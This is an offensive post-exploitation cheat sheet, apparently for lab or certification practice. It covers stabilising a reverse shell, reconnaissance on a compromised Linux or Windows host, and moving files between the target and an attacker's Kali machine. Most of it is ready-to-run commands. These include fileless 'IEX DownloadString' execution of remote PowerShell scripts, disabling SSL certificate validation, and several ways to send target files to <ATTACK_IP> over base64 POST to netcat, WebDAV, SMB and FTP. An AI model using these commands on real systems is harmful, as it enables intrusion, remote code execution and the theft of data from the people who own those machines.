# Post-Initial Access Checklist (Before File Transfer)

## 1. Stabilize Your Shell (Do Not Lose Access)
* **How to Use:** Basic reverse shells break easily if you press `Ctrl+C` or run interactive tools. Upgrade it first.

**Linux (Spawn Full TTY):**
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

## 2. Check Who & Where You Are (Situational Awareness)
* **How to Use:** Find out your current user privileges, machine name, and current directory.

**Linux:**
```bash
whoami && id && hostname && pwd
```

**Windows:**
```cmd
whoami /all & hostname & cd
```

---

## 3. Check OS & Architecture (32-bit vs 64-bit)
* **How to Use:** Check the exact OS version and architecture so you upload the matching binary (`x64` vs `x86`).

**Linux:**
```bash
uname -a && cat /etc/os-release
```

**Windows:**
```cmd
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
```

---

## 4. Find a Writable Folder (Where to Save Tools)
* **How to Use:** Most system folders block file creation. Move into a public temp folder before downloading anything.

**Linux (Move to `/tmp` or `/dev/shm`):**
```bash
cd /tmp
```

**Windows (Move to `Public` or `Temp`):**
```cmd
cd C:\Users\Public
```

---

## 5. Check Available Transfer Tools on Target
* **How to Use:** Check which built-in tools exist on the target to choose the easiest transfer method.

**Linux:**
```bash
which wget curl python3 nc scp base64
```

**Windows:**
```cmd
where powershell certutil curl bitsadmin ftp
```

---

## 6. Test Outbound Connection to Your Kali Machine
* **How to Use:** Start a listener (`python3 -m http.server 80`) or `tcpdump` on Kali, then test if the target can reach your IP. If blocked, use **Base64 Copy-Paste**.

**Linux (Test HTTP Reachability):**
```bash
curl -I http://<ATTACK_IP>
```

**Windows (Test HTTP Reachability):**
```powershell
iwr http://<ATTACK_IP> -UseBasicParsing
```





# Windows File Transfer Commands

> **Quick Placeholder Guide (Change these values for your lab):**
> - `<ATTACK_IP>`: Your Kali VPN (`tun0`) IP address.
> - `<PORT>`: Port number (e.g., `80`, `8000`, or `21`).
> - `<FILE_NAME>` / `<OUTPUT_FILE_NAME>`: Exact file name with extension (e.g., `upload.zip`).
> - `<LOCAL_FOLDER_PATH>`: Folder path on your Kali machine (e.g., `/home/kali/Pictures`).
> - `<WINDOWS_SAVE_PATH>`: Destination folder on Windows (e.g., `C:\Users\Public`).
> - `<WINDOWS_TARGET_FILE_PATH>`: Full path of the file on Windows you want to upload.
> - `<BASE64_STRING>`: The long encoded text string generated from a file.

---

## 1. Download (Kali to Windows)

### A. SMB (Port 445)
**How to Use:** Start an SMB server on Kali pointing to the folder where your file is saved, then copy the file from Windows `cmd.exe`.

**Kali (Start Guest SMB Server):**
~~~bash
sudo impacket-smbserver share -smb2support <LOCAL_FOLDER_PATH>
~~~

**Windows (`cmd.exe` — Copy File):**
~~~cmd
copy \\<ATTACK_IP>\share\<FILE_NAME>
~~~

**With Credentials (Use this if Windows blocks guest access):**
**How to Use:** Start the SMB server with a username and password on Kali, mount it as drive `n:` on Windows, and copy the file.

**Kali (Start Authenticated SMB Server):**
~~~bash
sudo impacket-smbserver share -smb2support <LOCAL_FOLDER_PATH> -user test -password test
~~~

**Windows (`cmd.exe` — Mount Drive & Copy):**
~~~cmd
net use n: \\<ATTACK_IP>\share /user:test test
copy n:\<FILE_NAME>
~~~

---

### B. PowerShell Web Download (HTTP/HTTPS)
**How to Use:** Start a Python web server on Kali inside the folder where your file is saved, then run one of the PowerShell commands on Windows.

**Kali (Start HTTP Server):**
~~~bash
python3 -m http.server <PORT>
~~~

**Windows (Save to Disk — `Net.WebClient`):**
~~~powershell
(New-Object Net.WebClient).DownloadFile('http://<ATTACK_IP>/<FILE_NAME>', '<WINDOWS_SAVE_PATH>\<FILE_NAME>')
~~~

**Windows (Save to Disk — `Invoke-WebRequest`):**
~~~powershell
iwr http://<ATTACK_IP>/<FILE_NAME> -OutFile <WINDOWS_SAVE_PATH>\<FILE_NAME>
~~~

**Windows (Fileless in RAM — Runs script directly without saving to disk):**
~~~powershell
IEX (New-Object Net.WebClient).DownloadString('http://<ATTACK_IP>/<SCRIPT_NAME>.ps1')
~~~

**Windows (Bypass Internet Explorer First-Launch Error):**
~~~powershell
iwr http://<ATTACK_IP>/<FILE_NAME> -UseBasicParsing -OutFile <WINDOWS_SAVE_PATH>\<FILE_NAME>
~~~

**Windows (Bypass Untrusted SSL Certificate Error on HTTPS):**
~~~powershell
[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}
~~~

---

### C. Base64 (No Network Transfer Needed)
**How to Use:** Convert the file into a single-line text string on Kali, copy-paste it into Windows PowerShell to turn it back into a file, and check the MD5 hash to confirm it matches.

**Kali (Check MD5 Hash & Encode File to Base64):**
~~~bash
md5sum <FILE_NAME>
cat <FILE_NAME> | base64 -w 0; echo
~~~

**Windows (Decode Base64 & Verify MD5 Hash):**
~~~powershell
[IO.File]::WriteAllBytes("<WINDOWS_SAVE_PATH>\<FILE_NAME>", [Convert]::FromBase64String("<BASE64_STRING>"))
Get-FileHash <WINDOWS_SAVE_PATH>\<FILE_NAME> -Algorithm md5
~~~

---

### D. FTP Download (Port 21)
**How to Use:** Start `pyftpdlib` on Kali, then download the file using PowerShell or by feeding commands to `ftp.exe` in a basic shell.

**Kali (Start FTP Server):**
~~~bash
sudo python3 -m pyftpdlib --port <PORT>
~~~

**Windows (PowerShell Download):**
~~~powershell
(New-Object Net.WebClient).DownloadFile('ftp://<ATTACK_IP>/<FILE_NAME>', '<WINDOWS_SAVE_PATH>\<FILE_NAME>')
~~~

**Windows (`cmd.exe` — Non-Interactive Shell):**
~~~cmd
echo open <ATTACK_IP> > ftpcommand.txt
echo USER anonymous >> ftpcommand.txt
echo binary >> ftpcommand.txt
echo GET <FILE_NAME> >> ftpcommand.txt
echo bye >> ftpcommand.txt
ftp -v -n -s:ftpcommand.txt
~~~

---

## 2. Upload (Windows to Kali)

### A. Base64
**How to Use:** Convert the target Windows file into a Base64 text string in PowerShell, copy the output, and decode it back into a file on Kali.

**Windows (Encode File to Base64):**
~~~powershell
[Convert]::ToBase64String((Get-Content -path "<WINDOWS_TARGET_FILE_PATH>" -Encoding byte))
~~~

**Kali (Decode Base64 Back to File):**
~~~bash
echo "<BASE64_STRING>" | base64 -d > <OUTPUT_FILE_NAME>
~~~

---

### B. PowerShell Web Upload (`uploadserver` / Netcat)
**How to Use:** Run `uploadserver` on Kali and upload files using `PSUpload.ps1`, OR listen with Netcat (`nc`) and send the Base64 file over HTTP POST.

**Kali (Start Python Upload Server):**
~~~bash
python3 -m uploadserver
~~~

**Windows (Upload via `PSUpload.ps1`):**
~~~powershell
IEX(New-Object Net.WebClient).DownloadString('http://<ATTACK_IP>/PSUpload.ps1')
Invoke-FileUpload -Uri http://<ATTACK_IP>:<PORT>/upload -File <WINDOWS_TARGET_FILE_PATH>
~~~

**Kali (Alternative — Netcat Listener):**
~~~bash
nc -lvnp <PORT>
~~~

**Windows (Alternative — Send Base64 via HTTP POST to Netcat):**
~~~powershell
$b64 = [System.convert]::ToBase64String((Get-Content -Path '<WINDOWS_TARGET_FILE_PATH>' -Encoding Byte))
Invoke-WebRequest -Uri http://<ATTACK_IP>:<PORT>/ -Method POST -Body $b64
~~~

---

### C. WebDAV (SMB Over HTTP — Port 80)
**How to Use:** Start `wsgidav` on Kali (Port 80), then copy the Windows file to `\DavWWWRoot\` to bypass firewalls that block normal SMB (Port 445).

**Kali (Start WebDAV Server):**
~~~bash
sudo wsgidav --host=0.0.0.0 --port=<PORT> --root=<LOCAL_FOLDER_PATH> --auth=anonymous
~~~

**Windows (`cmd.exe` — Copy File Over WebDAV):**
~~~cmd
copy <WINDOWS_TARGET_FILE_PATH> \\<ATTACK_IP>\DavWWWRoot\
~~~

---

### D. FTP Upload (Port 21)
**How to Use:** Start `pyftpdlib` with `--write` permission on Kali, then upload files from Windows using PowerShell or `ftpcommand.txt`.

**Kali (Start Writable FTP Server):**
~~~bash
sudo python3 -m pyftpdlib --port <PORT> --write
~~~

**Windows (PowerShell Upload):**
~~~powershell
(New-Object Net.WebClient).UploadFile('ftp://<ATTACK_IP>/<OUTPUT_FILE_NAME>', '<WINDOWS_TARGET_FILE_PATH>')
~~~

**Windows (`cmd.exe` — Non-Interactive Shell):**
~~~cmd
echo open <ATTACK_IP> > ftpcommand.txt
echo USER anonymous >> ftpcommand.txt
echo binary >> ftpcommand.txt
echo PUT <WINDOWS_TARGET_FILE_PATH> >> ftpcommand.txt
echo bye >> ftpcommand.txt
ftp -v -n -s:ftpcommand.txt
~~~
